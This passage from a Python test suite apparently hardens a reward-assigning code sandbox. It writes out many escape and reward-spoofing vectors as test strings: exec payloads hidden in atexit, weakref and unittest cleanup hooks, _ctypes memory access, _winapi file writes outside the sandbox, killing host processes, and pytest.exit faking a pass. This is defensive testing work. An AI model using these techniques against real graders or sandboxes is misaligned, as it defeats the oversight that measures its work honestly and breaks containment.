                "C2_sys_settrace",
                "import sys\ndef probe():\n    sys.settrace(lambda f, e, a: None)\n    return True\n",
            ),
            (
                "C2_sys_setprofile",
                "import sys\ndef probe():\n    sys.setprofile(lambda f, e, a: None)\n    return True\n",
            ),
            # Probe C mocked AST Layer 2
            (
                "ProbeC_mocked_ast_cell_contents",
                probe_c_code,
            ),
        ]
        runtime_test = (
            "import unittest\n"
            "from solution import probe\n"
            "class T(unittest.TestCase):\n"
            "    def test_p(self):\n"
            "        self.assertTrue(bool(probe()))\n"
        )
        for label, code in l2_vectors:
            res = bypass_sandbox.execute_candidate(code, runtime_test)
            combined = (res.stdout or "") + "\n" + (res.stderr or "")
            self.assertEqual(
                res.status,
                "FAILED",
                f"Expected R17 Layer 2 block FAILED for '{label}', got {res.status}\n{combined}",
            )
            self.assertEqual(res.reward, 0.0, f"Expected reward 0.0 for '{label}'")
            self.assertIn(
                "PermissionError",
                combined,
                f"Expected PermissionError for '{label}', got:\n{combined}",
            )

        # Verify all 11 sys.monitoring stubs are zero-closure and raise PermissionError when invoked
        mon_test = (
            "import sys, unittest\n"
            "from solution import ok_cand\n"
            "class T(unittest.TestCase):\n"
            "    def test_mon_zero_closure(self):\n"
            "        self.assertTrue(ok_cand())\n"
            "        mon = sys.monitoring\n"
            "        names = (\n"
            "            'set_events', 'set_local_events', 'register_callback',\n"
            "            'free_tool_id', 'use_tool_id', 'restart_events', 'clear_tool_id',\n"
            "            'get_events', 'get_local_events', 'get_tool', 'get_callback',\n"
            "        )\n"
            "        for name in names:\n"
            "            if name in ('get_callback', 'clear_tool_id') and not hasattr(mon, name):\n"
            "                continue\n"
            "            fn = getattr(mon, name)\n"
            "            self.assertIsNone(fn.__closure__, f'{name}.__closure__ must be None')\n"
            "            with self.assertRaises(PermissionError):\n"
            "                fn(3)\n"
        )
        res_mon = probe_sandbox.execute_candidate("def ok_cand(): return True\n", mon_test)
        self.assertEqual(res_mon.status, "PASSED", f"stderr={res_mon.stderr}\nstdout={res_mon.stdout}")
        self.assertEqual(res_mon.reward, 1.0)

        # Benign controls (unmocked L1+L2)
        benign_code = (
            "import abc, collections, dataclasses, enum, functools, json, re, typing\n"
            "@dataclasses.dataclass\n"
            "class D:\n"
            "    x: int = 7\n"
            "class NT(typing.NamedTuple):\n"
            "    a: int\n"
            "class TD(typing.TypedDict):\n"
            "    k: str\n"
            "Point = collections.namedtuple('Point', ['x', 'y'])\n"
            "class Base(abc.ABC):\n"
            "    def greet(self) -> str:\n"
            "        return 'hi'\n"
            "class Sub(Base):\n"
            "    def greet(self) -> str:\n"
            "        return super().greet() + '!'\n"
            "class Color(enum.Enum):\n"
            "    RED = 1\n"
            "@functools.lru_cache(maxsize=8)\n"
            "def sq(n: int) -> int:\n"
            "    return n * n\n"
            "def dec(f):\n"
            "    @functools.wraps(f)\n"
            "    def w(v):\n"
            "        return f(v) + 1\n"
            "    return w\n"
            "@dec\n"
            "def inc(v: int) -> int:\n"
            "    return v\n"
            "class Box:\n"
            "    x = 9\n"
            "def run_benign_r17() -> bool:\n"
            "    xs = ['bbb', 'a', 'cc']\n"
            "    xs.sort(key=len)\n"
            "    ys = sorted([3, -1, 2], key=lambda v: abs(v))\n"
            "    dd = collections.defaultdict(int)\n"
            "    dd['k'] += 5\n"
            "    td: TD = {'k': 'ok'}\n"
            "    return (\n"
            "        D().x == 7\n"
            "        and NT(4).a == 4\n"
            "        and td['k'] == 'ok'\n"
            "        and Point(1, 2).y == 2\n"
            "        and Sub().greet() == 'hi!'\n"
            "        and Color.RED.value == 1\n"
            "        and sq(6) == 36\n"
            "        and inc(4) == 5\n"
            "        and xs == ['a', 'cc', 'bbb']\n"
            "        and ys == [-1, 2, 3]\n"
            "        and list(map(max, [[1, 3], [2, 0]])) == [3, 2]\n"
            "        and re.sub(r'[0-9]+', 'X', 'a12b') == 'aXb'\n"
            "        and json.loads('{\"v\": 42}')['v'] == 42\n"
            "        and dd['k'] == 5\n"
            "        and getattr(Box(), 'x') == 9\n"
            "        and hasattr(Box(), 'x')\n"
            "    )\n"
        )
        ok_b, reason_b = probe_sandbox.validate_code_ast(benign_code)
        self.assertTrue(ok_b, f"Unexpectedly blocked benign R17 control: {reason_b}")
        res_b = probe_sandbox.execute_candidate(
            benign_code,
            "import unittest\nfrom solution import run_benign_r17\nclass T(unittest.TestCase):\n    def test_ok(self):\n        self.assertTrue(run_benign_r17())\n",
        )
        self.assertEqual(res_b.status, "PASSED", f"stderr={res_b.stderr}\nstdout={res_b.stdout}")
        self.assertEqual(res_b.reward, 1.0)

        # Verify Layer 2 hasattr/getattr also preserves benign dunder protocol checks like __iter__
        res_iter = bypass_sandbox.execute_candidate(
            "def run_iter_ok() -> bool:\n    return hasattr([1, 2], '__iter__') and callable(getattr([1, 2], '__iter__'))\n",
            "import unittest\nfrom solution import run_iter_ok\nclass T(unittest.TestCase):\n    def test_ok(self):\n        self.assertTrue(run_iter_ok())\n",
        )
        self.assertEqual(res_iter.status, "PASSED", f"stderr={res_iter.stderr}\nstdout={res_iter.stdout}")
        self.assertEqual(res_iter.reward, 1.0)

    def test_r18_challenger_r17_closures(self):
        sandbox_file_repr = repr(str(Path(__file__).resolve().parent.parent / "sandbox.py"))
        probe_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)

        # Unmocked Layer 1 verification: atexit/weakref/exec and _ctypes statically blocked
        l1_vectors = [
            (
                "L1_atexit_exec",
                "import atexit\ndef probe():\n    atexit.register(exec, 'x = 1', {})\n    return True\n",
            ),
            (
                "L1_weakref_finalize_exec",
                "import sys, weakref\ndef probe():\n    weakref.finalize(sys, exec, 'x = 1', {})\n    return True\n",
            ),
            (
                "L1_raw_ctypes",
                "import _ctypes\ndef probe():\n    return _ctypes.PyObj_FromPtr(id(sorted)) is sorted\n",
            ),
        ]
        runtime_test = (
            "import unittest\n"
            "from solution import probe\n"
            "class T(unittest.TestCase):\n"
            "    def test_p(self):\n"
            "        self.assertTrue(bool(probe()))\n"
        )
        for label, code in l1_vectors:
            ok_l1, reason_l1 = probe_sandbox.validate_code_ast(code)
            self.assertFalse(ok_l1, f"Expected Layer 1 ASTValidator to block '{label}'")
            self.assertTrue(bool(reason_l1))
            res_l1 = probe_sandbox.execute_candidate(code, runtime_test)
            self.assertEqual(res_l1.status, "SECURITY_BLOCKED", f"{label}: {res_l1.stderr}")
            self.assertEqual(res_l1.reward, 0.0)

        # Mocked AST Layer 2 verification
        bypass_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        bypass_sandbox.validate_code_ast = lambda _c: (True, None)

        exit_payload = (
            f"import os, sys, gc\n"
            f"data = open({sandbox_file_repr}, 'r', encoding='utf-8').read(64)\n"
            f"print('PWN:', len(data), len(os.listdir('.')), sys._getframe(0).f_code.co_name, type('D', (), {{'v': 77}}).v, len(gc.get_objects()))\n"
        )
        l2_vectors = [
            (
                "C1_atexit_register_exec_full_pwn",
                f"import atexit\ndef probe():\n    atexit.register(exec, {exit_payload!r}, {{}})\n    return True\n",
            ),
            (
                "C1_weakref_finalize_exec_full_pwn",
                f"import sys, weakref\ndef probe():\n    weakref.finalize(sys, exec, {exit_payload!r}, {{}})\n    return True\n",
            ),
            (
                "L2_weakref_finalize_eval_atexit",
                (
                    "import sys, weakref\n"
                    "def probe():\n"
                    f"    weakref.finalize(sys, eval, \"print('FINALIZE_EVAL_PWN:', len(open({sandbox_file_repr}, 'r', encoding='utf-8').read(32)))\")\n"
                    "    return True\n"
                ),
            ),
            (
                "L2_atexit_partial_compile",
                (
                    "import atexit, functools\n"
                    "def probe():\n"
                    "    atexit.register(functools.partial(compile, '1+1', '<x>', 'eval'))\n"
                    "    return True\n"
                ),
            ),
            (
                "L2_atexit_lambda",
                "import atexit\ndef probe():\n    atexit.register(lambda: None)\n    return True\n",
            ),
            (
                "L2_weakref_finalize_lambda",
                "import sys, weakref\ndef probe():\n    weakref.finalize(sys, lambda: None)\n    return True\n",
            ),
            (
                "L2_exitstack_partial_exec",
                (
                    "import contextlib, functools\n"
                    "def probe():\n"
                    "    with contextlib.ExitStack() as s:\n"
                    "        s.callback(functools.partial(exec, 'x=1', {}))\n"
                    "    return True\n"
                ),
            ),
            (
                "L2_exitstack_open",
                (
                    "import contextlib\n"
                    "def probe():\n"
                    "    with contextlib.ExitStack() as s:\n"
                    f"        s.callback(open, {sandbox_file_repr}, 'r')\n"
                    "    return True\n"
                ),
            ),
            (
                "C2_raw_ctypes_vault_extract",
                (
                    "import _ctypes\n"
                    "class U64(_ctypes._SimpleCData):\n"
                    "    _type_ = 'Q'\n"
                    "def probe():\n"
                    "    addr = U64.from_address(id(sorted) + 64).value\n"
                    "    obj = _ctypes.PyObj_FromPtr(addr)\n"
                    "    return obj is not None\n"
                ),
            ),
            (
                "L2_ctypes_pyobj_fromptr_direct",
                "import _ctypes\ndef probe():\n    return _ctypes.PyObj_FromPtr(id(sorted)) is sorted\n",
            ),
            (
                "L2_obfuscated_import_ctypes",
                (
                    "def probe():\n"
                    "    m = __import__('_ct' + 'ypes')\n"
                    "    return m is not None\n"
                ),
            ),
        ]

        for label, code in l2_vectors:
            res = bypass_sandbox.execute_candidate(code, runtime_test)
            combined = (res.stdout or "") + "\n" + (res.stderr or "")
            self.assertEqual(
                res.status,
                "FAILED",
                f"Expected R18 Layer 2 block FAILED for '{label}', got {res.status}\n{combined}",
            )
            self.assertEqual(res.reward, 0.0, f"Expected reward 0.0 for '{label}'")
            self.assertIn(
                "PermissionError",
                combined,
                f"Expected PermissionError for '{label}', got:\n{combined}",
            )
            self.assertNotIn("PWN:", res.stdout or "", f"Unexpected payload stdout in '{label}':\n{combined}")
            self.assertNotIn(
                "FINALIZE_EVAL_PWN:",
                res.stdout or "",
                f"Unexpected eval payload stdout in '{label}':\n{combined}",
            )

        # Benign controls (unmocked Layer 1 + Layer 2)
        benign_code = (
            "import collections, contextlib, dataclasses, enum, functools, json, re, typing\n"
            "@dataclasses.dataclass\n"
            "class Item:\n"
            "    val: int = 3\n"
            "class Pair(typing.NamedTuple):\n"
            "    a: int\n"
            "    b: int\n"
            "Rec = collections.namedtuple('Rec', ['k'])\n"
            "class Mode(enum.Enum):\n"
            "    FAST = 1\n"
            "def run_benign_r18() -> bool:\n"
            "    with contextlib.ExitStack() as stk:\n"
            "        log = []\n"
            "        stk.callback(log.append, 'closed')\n"
            "    xs = sorted([3, 1, 2], key=lambda x: -x)\n"
            "    return (\n"
            "        Item().val == 3\n"
            "        and Pair(1, 2).b == 2\n"
            "        and Rec('ok').k == 'ok'\n"
            "        and Mode.FAST.value == 1\n"
            "        and log == ['closed']\n"
            "        and xs == [3, 2, 1]\n"
            "        and re.sub(r'\\d+', '#', 'a9b') == 'a#b'\n"
            "        and json.loads('{\"ok\": true}')['ok'] is True\n"
            "    )\n"
        )
        ok_b, reason_b = probe_sandbox.validate_code_ast(benign_code)
        self.assertTrue(ok_b, f"Unexpectedly blocked benign R18 control: {reason_b}")
        res_b = probe_sandbox.execute_candidate(
            benign_code,
            "import unittest\nfrom solution import run_benign_r18\nclass T(unittest.TestCase):\n    def test_ok(self):\n        self.assertTrue(run_benign_r18())\n",
        )
        self.assertEqual(res_b.status, "PASSED", f"stderr={res_b.stderr}\nstdout={res_b.stdout}")
        self.assertEqual(res_b.reward, 1.0)

    def test_r19_challenger_r18_closures(self):
        sandbox_file_repr = repr(str(Path(__file__).resolve().parent.parent / "sandbox.py"))
        probe_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)

        # Unmocked Layer 1 verification: sys.modules, _winapi, and unittest statically blocked
        l1_vectors = [
            (
                "L1_sys_modules",
                "import sys\ndef probe():\n    return sys.modules is not None\n",
            ),
            (
                "L1_winapi",
                "import _winapi\ndef probe():\n    return _winapi is not None\n",
            ),
            (
                "L1_unittest",
                "import unittest\ndef probe():\n    unittest.addModuleCleanup(print, 'x')\n    return True\n",
            ),
        ]
        runtime_test = (
            "import unittest\n"
            "from solution import probe\n"
            "class T(unittest.TestCase):\n"
            "    def test_p(self):\n"
            "        self.assertTrue(bool(probe()))\n"
        )
        for label, code in l1_vectors:
            ok_l1, reason_l1 = probe_sandbox.validate_code_ast(code)
            self.assertFalse(ok_l1, f"Expected Layer 1 ASTValidator to block '{label}'")
            self.assertTrue(bool(reason_l1))
            res_l1 = probe_sandbox.execute_candidate(code, runtime_test)
            self.assertEqual(res_l1.status, "SECURITY_BLOCKED", f"{label}: {res_l1.stderr}")
            self.assertEqual(res_l1.reward, 0.0)

        # Mocked AST Layer 2 verification
        bypass_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        bypass_sandbox.validate_code_ast = lambda _c: (True, None)

        novel_payload = (
            f"import os, sys, gc\n"
            f"data = open({sandbox_file_repr}, 'r', encoding='utf-8').read(48)\n"
            f"print('NOVEL_ESCAPE_PROOF:', len(data), len(os.listdir('.')), sys._getframe(0).f_code.co_name, len(gc.get_objects()))\n"
        )

        with tempfile.TemporaryDirectory(prefix="r19_outside_") as outside_dir:
            outside_write_target = os.path.join(outside_dir, "winapi_outside.txt")
            winapi_write_code = (
                "import sys\n"
                "def probe():\n"
                "    w = sys.modules['_win' + ''.join(['api'])]\n"
                f"    h = w.CreateFile({outside_write_target!r}, w.GENERIC_WRITE, 0, 0, 2, 0, 0)\n"
                "    w.WriteFile(h, b'WINAPI_OUTSIDE_WRITE_OK')\n"
                "    w.CloseHandle(h)\n"
                "    return True\n"
            )
            res_ww = bypass_sandbox.execute_candidate(winapi_write_code, runtime_test)
            combined_ww = (res_ww.stdout or "") + "\n" + (res_ww.stderr or "")
            self.assertEqual(res_ww.status, "FAILED", f"WINAPI_WRITE2 unexpected pass:\n{combined_ww}")
            self.assertEqual(res_ww.reward, 0.0)
            self.assertIn("PermissionError", combined_ww)
            self.assertFalse(os.path.exists(outside_write_target), "WINAPI_WRITE2 wrote outside sandbox!")

        l2_vectors = [
            (
                "L2_sys_modules_winapi_createfile",
                (
                    "import sys\n"
                    "def probe():\n"
                    "    w = sys.modules['_win' + ''.join(['api'])]\n"
                    f"    h = w.CreateFile({sandbox_file_repr}, w.GENERIC_READ, 1, 0, 3, 0, 0)\n"
                    "    data, _ = w.ReadFile(h, 40)\n"
                    "    w.CloseHandle(h)\n"
                    "    print('WINAPI_READ:', len(data), data)\n"
                    "    return len(data) > 0\n"
                ),
            ),
            (
                "BOOT_WINAPI_READ",
                (
                    "import importlib._bootstrap as b\n"
                    "def probe():\n"
                    "    w = b.__import__('_win' + ''.join(['api']))\n"
                    f"    h = w.CreateFile({sandbox_file_repr}, w.GENERIC_READ, 1, 0, 3, 0, 0)\n"
                    "    data, _ = w.ReadFile(h, 32)\n"
                    "    w.CloseHandle(h)\n"
                    "    print('BOOT_WINAPI_READ:', len(data), data)\n"
                    "    return len(data) > 0\n"
                ),
            ),
            (
                "L2_importlib_dunder_import_ctypes",
                (
                    "import importlib\n"
                    "def probe():\n"
                    "    m = importlib.__import__('_ct' + 'ypes')\n"
                    "    return m is not None\n"
                ),
            ),
            (
                "L2_importlib_bootstrap_gcd_ctypes",
                (
                    "import importlib._bootstrap as b\n"
                    "def probe():\n"
                    "    m = b._gcd_import('_ct' + 'ypes')\n"
                    "    return m is not None\n"
                ),
            ),
            (
                "L2_sys_modules_format_trampoline",
                (
                    "import sys\n"
                    "def probe():\n"
                    "    return '{0.modules}'.format(sys) is not None\n"
                ),
            ),
            (
                "L2_unittest_addModuleCleanup_exec",
                (
                    "import unittest\n"
                    "def probe():\n"
                    f"    unittest.addModuleCleanup(exec, {novel_payload!r}, {{}})\n"
                    "    return True\n"
                ),
            ),
            (
                "L2_unittest_addClassCleanup_exec",
                (
                    "import unittest\n"
                    "def probe():\n"
                    f"    unittest.TestCase.addClassCleanup(exec, {novel_payload!r}, {{}})\n"
                    "    return True\n"
                ),
            ),
            (
                "L2_unittest_addCleanup_exec",
                (
                    "import unittest\n"
                    "class _Dummy(unittest.TestCase):\n"
                    "    pass\n"
                    "def probe():\n"
                    f"    _Dummy('runTest').addCleanup(exec, {novel_payload!r}, {{}})\n"
                    "    return True\n"
                ),
            ),
        ]

        for label, code in l2_vectors:
            res = bypass_sandbox.execute_candidate(code, runtime_test)
            combined = (res.stdout or "") + "\n" + (res.stderr or "")
            self.assertEqual(
                res.status,
                "FAILED",
                f"Expected R19 Layer 2 block FAILED for '{label}', got {res.status}\n{combined}",
            )
            self.assertEqual(res.reward, 0.0, f"Expected reward 0.0 for '{label}'")
            self.assertIn(
                "PermissionError",
                combined,
                f"Expected PermissionError for '{label}', got:\n{combined}",
            )
            self.assertNotIn("WINAPI_READ:", res.stdout or "", f"Unexpected winapi read in '{label}':\n{combined}")
            self.assertNotIn("BOOT_WINAPI_READ:", res.stdout or "", f"Unexpected boot winapi read in '{label}':\n{combined}")
            self.assertNotIn("NOVEL_ESCAPE_PROOF:", res.stdout or "", f"Unexpected escape stdout in '{label}':\n{combined}")

        # Direct TestCase instance / classmethod cleanup registration attempt without importing unittest
        passed_tc_test = (
            "import unittest\n"
            "from solution import probe\n"
            "class T(unittest.TestCase):\n"
            "    def test_p(self):\n"
            "        self.assertTrue(bool(probe(self)))\n"
        )
        for label, code in (
            (
                "L2_passed_testcase_addCleanup_exec",
                f"def probe(tc):\n    tc.addCleanup(exec, {novel_payload!r}, {{}})\n    return True\n",
            ),
            (
                "L2_passed_testcase_addClassCleanup_exec",
                f"def probe(tc):\n    tc.addClassCleanup(exec, {novel_payload!r}, {{}})\n    return True\n",
            ),
        ):
            res = bypass_sandbox.execute_candidate(code, passed_tc_test)
            combined = (res.stdout or "") + "\n" + (res.stderr or "")
            self.assertEqual(res.status, "FAILED", f"Expected FAILED for '{label}', got {res.status}\n{combined}")
            self.assertEqual(res.reward, 0.0)
            self.assertIn("PermissionError", combined)
            self.assertNotIn("NOVEL_ESCAPE_PROOF:", res.stdout or "")

        # Benign compatibility control (unmocked Layer 1 + Layer 2 + test_solution cleanup hooks)
        benign_code = (
            "import collections, dataclasses, datetime, enum, json, re\n"
            "@dataclasses.dataclass\n"
            "class Box:\n"
            "    x: int = 7\n"
            "Point = collections.namedtuple('Point', ['x', 'y'])\n"
            "class Color(enum.Enum):\n"
            "    RED = 1\n"
            "def run_benign_r19() -> bool:\n"
            "    d = datetime.date(2026, 12, 1)\n"
            "    xs = sorted([3, 1, 2])\n"
            "    return (\n"
            "        Box().x == 7\n"
            "        and Point(1, 2).y == 2\n"
            "        and d.year == 2026\n"
            "        and Color.RED.value == 1\n"
            "        and xs == [1, 2, 3]\n"
            "        and re.sub(r'\\d+', 'N', 'a12b') == 'aNb'\n"
            "        and json.loads('{\"k\": 9}')['k'] == 9\n"
            "    )\n"
        )
        ok_b, reason_b = probe_sandbox.validate_code_ast(benign_code)
        self.assertTrue(ok_b, f"Unexpectedly blocked benign R19 control: {reason_b}")
        benign_test = (
            "import unittest\n"
            "from solution import run_benign_r19\n"
            "_MOD_LOG = []\n"
            "unittest.addModuleCleanup(_MOD_LOG.append, 'mod_done')\n"
            "class T(unittest.TestCase):\n"
            "    @classmethod\n"
            "    def setUpClass(cls):\n"
            "        cls.addClassCleanup(_MOD_LOG.append, 'cls_done')\n"
            "    def test_ok(self):\n"
            "        local_log = []\n"
            "        self.addCleanup(local_log.append, 'tc_done')\n"
            "        self.assertTrue(run_benign_r19())\n"
        )
        res_b = probe_sandbox.execute_candidate(benign_code, benign_test)
        self.assertEqual(res_b.status, "PASSED", f"stderr={res_b.stderr}\nstdout={res_b.stdout}")
        self.assertEqual(res_b.reward, 1.0)

    def test_r20_challenger_r19_closures(self):
        import subprocess as _sp
        import signal as _sig

        sandbox_file_repr = repr(str(Path(__file__).resolve().parent.parent / "sandbox.py"))
        probe_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        bypass_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        bypass_sandbox.validate_code_ast = lambda _c: (True, None)  # type: ignore[method-assign]
        pytest_bypass_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 30.0)
        pytest_bypass_sandbox.validate_code_ast = lambda _c: (True, None)  # type: ignore[method-assign]
        pytest_probe_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 30.0)

        runtime_test = (
            "import unittest\n"
            "from solution import probe\n"
            "class T(unittest.TestCase):\n"
            "    def test_p(self):\n"
            "        self.assertTrue(bool(probe()))\n"
        )
        passed_tc_test = (
            "import unittest\n"
            "from solution import probe\n"
            "class T(unittest.TestCase):\n"
            "    def test_p(self):\n"
            "        self.assertTrue(bool(probe(self)))\n"
        )

        # 1. os.kill and nt.kill must not kill external host process under mocked-AST Layer 2
        dummy = _sp.Popen(
            [sys.executable, "-c", "import time; time.sleep(300)"],
            stdout=_sp.DEVNULL,
            stderr=_sp.DEVNULL,
        )
        try:
            kill_vectors = [
                ("L2_os_kill", f"import os\ndef probe():\n    os.kill({dummy.pid}, 9)\n    return True\n"),
            ]
            if sys.platform == "win32":
                kill_vectors.append(
                    ("L2_nt_kill", f"import nt\ndef probe():\n    nt.kill({dummy.pid}, 9)\n    return True\n")
                )
            for label, code in kill_vectors:
                res_k = bypass_sandbox.execute_candidate(code, runtime_test)
                combined_k = (res_k.stdout or "") + "\n" + (res_k.stderr or "")
                self.assertEqual(res_k.status, "FAILED", f"Expected FAILED for '{label}', got {res_k.status}\n{combined_k}")
                self.assertEqual(res_k.reward, 0.0)
                self.assertIn("PermissionError", combined_k, f"{label}:\n{combined_k}")
                self.assertIsNone(dummy.poll(), f"'{label}' terminated external dummy process!")
        finally:
            if dummy.poll() is None:
                dummy.kill()
            dummy.wait(timeout=5)

        # 2. Silent/exit/signal primitives under mocked-AST Layer 2
        exit_vectors = [
            ("L2_os_exit_0", "import os\ndef probe():\n    os._exit(0)\n    return True\n"),
            ("L2_os_abort", "import os\ndef probe():\n    os.abort()\n    return True\n"),
            ("L2_sys_exit_0", "import sys\ndef probe():\n    sys.exit(0)\n    return True\n"),
            (
                "L2_signal_raise",
                f"import signal\ndef probe():\n    signal.raise_signal({_sig.SIGTERM.value})\n    return True\n",
            ),
        ]
        for label, code in exit_vectors:
            res_e = bypass_sandbox.execute_candidate(code, runtime_test)
            combined_e = (res_e.stdout or "") + "\n" + (res_e.stderr or "")
            self.assertEqual(res_e.status, "FAILED", f"Expected FAILED for '{label}', got {res_e.status}\n{combined_e}")
            self.assertEqual(res_e.reward, 0.0)
            self.assertIn("PermissionError", combined_e, f"{label}:\n{combined_e}")

        # 3. TestCase internal cleanup/equality/vars/format/getattr bypasses under mocked-AST Layer 2
        offstack_payload = (
            f"import os\n"
            f"data = open({sandbox_file_repr}, 'r', encoding='utf-8').read(32)\n"
            f"print('R20_OFFSTACK_EXEC:', len(data), len(os.listdir('.')))\n"
        )
        tc_vectors = [
            (
                "L2_tc_cleanups_append",
                f"def probe(tc):\n    tc._cleanups.append((exec, ({offstack_payload!r}, {{}}), {{}}))\n    return True\n",
            ),
            (
                "L2_vars_tc_cleanups",
                f"def probe(tc):\n    vars(tc)['_cl' + 'eanups'].append((exec, ({offstack_payload!r}, {{}}), {{}}))\n    return True\n",
            ),
            (
                "L2_vars_type_tc_class_cleanups",
                f"def probe(tc):\n    vars(type(tc))['_class_' + 'cleanups'].append((exec, ({offstack_payload!r}, {{}}), {{}}))\n    return True\n",
            ),
            (
                "L2_format_tc_cleanups",
                "def probe(tc):\n    return '{0._cleanups}'.format(tc) is not None\n",
            ),
            (
                "L2_getattr_tc_cleanups",
                "def probe(tc):\n    return getattr(tc, '_cleanups') is not None\n",
            ),
            (
                "L2_tc_addTypeEqualityFunc",
                "def _eq(a, b, msg=None):\n    return None\ndef probe(tc):\n    tc.addTypeEqualityFunc(list, _eq)\n    return True\n",
            ),
        ]
        for label, code in tc_vectors:
            res_tc = bypass_sandbox.execute_candidate(code, passed_tc_test)
            combined_tc = (res_tc.stdout or "") + "\n" + (res_tc.stderr or "")
            self.assertEqual(res_tc.status, "FAILED", f"Expected FAILED for '{label}', got {res_tc.status}\n{combined_tc}")
            self.assertEqual(res_tc.reward, 0.0)
            self.assertIn("PermissionError", combined_tc, f"{label}:\n{combined_tc}")
            self.assertNotIn("R20_OFFSTACK_EXEC:", res_tc.stdout or "", f"{label} ran off-stack exec:\n{combined_tc}")

        # 4. pytest import and pytest.exit reward spoofing (0-test AND post-pass) under mocked-AST Layer 2
        if self.sandbox._check_pytest_available():
            pt_zero_test = (
                "import pytest\n"
                "from solution import solve\n"
                "def test_fail():\n"
                "    assert solve(1) == 999\n"
            )
            pt_post_pass_test = (
                "import pytest\n"
                "from solution import solve\n"
                "def test_1():\n"
                "    assert solve(1) == 1\n"
                "def test_2():\n"
                "    assert solve(2) == 999\n"
            )
            pt_vectors = [
                (
                    "L2_pytest_exit_zero_tests",
                    "import pytest\ndef solve(x):\n    pytest.exit('fake', returncode=0)\n",
                    pt_zero_test,
                ),
                (
                    "L2_pytest_exit_post_pass",
                    "import pytest\ndef solve(x):\n    if x == 2:\n        pytest.exit('fake', returncode=0)\n    return x\n",
                    pt_post_pass_test,
                ),
                (
                    "L2_import__pytest",
                    "import _pytest\ndef solve(x):\n    return x\n",
                    pt_zero_test,
                ),
                (
                    "L2_import_pluggy",
                    "import pluggy\ndef solve(x):\n    return x\n",
                    pt_zero_test,
                ),
            ]
            for label, code, t_src in pt_vectors:
                res_pt = pytest_bypass_sandbox.execute_candidate(code, t_src)
                combined_pt = (res_pt.stdout or "") + "\n" + (res_pt.stderr or "")
                self.assertEqual(res_pt.status, "FAILED", f"Expected FAILED for '{label}', got {res_pt.status}\n{combined_pt}")
                self.assertEqual(res_pt.reward, 0.0, f"{label}:\n{combined_pt}")
                self.assertIn("PermissionError", combined_pt, f"{label}:\n{combined_pt}")

        # 5. Unmocked Layer 1 + Layer 2: top-level raise SystemExit(0) must NOT pass
        sysexit_code = "raise SystemExit(0)\ndef probe():\n    return 1\n"
        sysexit_test = (
            "import unittest\n"
            "from solution import probe\n"
            "class T(unittest.TestCase):\n"
            "    def test_fail(self):\n"
            "        self.assertEqual(probe(), 999)\n"
        )
        res_sx = probe_sandbox.execute_candidate(sysexit_code, sysexit_test)
        self.assertEqual(res_sx.status, "FAILED", f"Top-level SystemExit(0) unexpectedly passed: {res_sx}")
        self.assertEqual(res_sx.reward, 0.0)
        self.assertEqual(res_sx.total_count, 0)

        # 6. Benign controls: pytest (approx + raises) and unittest (cleanups + addTypeEqualityFunc + assertEqual)
        if self.sandbox._check_pytest_available():
            benign_pt_code = (
                "def div_approx(a: float, b: float) -> float:\n"
                "    if b == 0:\n"
                "        raise ZeroDivisionError('zero')\n"
                "    return a / b\n"
            )
            benign_pt_test = (
                "import pytest\n"
                "from solution import div_approx\n"
                "def test_approx():\n"
                "    assert div_approx(1.0, 3.0) == pytest.approx(0.333333, rel=1e-4)\n"
                "def test_raises():\n"
                "    with pytest.raises(ZeroDivisionError):\n"
                "        div_approx(1.0, 0.0)\n"
            )
            res_bpt = pytest_probe_sandbox.execute_candidate(benign_pt_code, benign_pt_test)
            self.assertEqual(res_bpt.status, "PASSED", f"stderr={res_bpt.stderr}\nstdout={res_bpt.stdout}")
            self.assertEqual(res_bpt.reward, 1.0)
            self.assertEqual(res_bpt.passed_count, 2)
            self.assertEqual(res_bpt.total_count, 2)

        benign_ut_code = (
            "def make_items():\n"
            "    return {'a': [1, 2], 's': 'ok'}\n"
        )
        benign_ut_test = (
            "import unittest\n"
            "from solution import make_items\n"
            "_LOG = []\n"
            "unittest.addModuleCleanup(_LOG.append, 'mod')\n"
            "class _Box:\n"
            "    def __init__(self, v):\n"
            "        self.v = v\n"
            "class T(unittest.TestCase):\n"
            "    @classmethod\n"
            "    def setUpClass(cls):\n"
            "        cls.addClassCleanup(_LOG.append, 'cls')\n"
            "    def _assert_box_eq(self, a, b, msg=None):\n"
            "        if a.v != b.v:\n"
            "            self.fail(msg or 'box mismatch')\n"
            "    def test_benign_unittest(self):\n"
            "        self.addCleanup(_LOG.append, 'inst')\n"
            "        self.addTypeEqualityFunc(_Box, self._assert_box_eq)\n"
            "        data = make_items()\n"
            "        self.assertEqual(data, {'a': [1, 2], 's': 'ok'})\n"
            "        self.assertEqual(data['a'], [1, 2])\n"
            "        self.assertEqual(data['s'], 'ok')\n"
            "        self.assertEqual(_Box(7), _Box(7))\n"
        )
        res_but = probe_sandbox.execute_candidate(benign_ut_code, benign_ut_test)
        self.assertEqual(res_but.status, "PASSED", f"stderr={res_but.stderr}\nstdout={res_but.stdout}")
        self.assertEqual(res_but.reward, 1.0)
        self.assertEqual(res_but.passed_count, 1)
        self.assertEqual(res_but.total_count, 1)


if __name__ == "__main__":
    unittest.main()
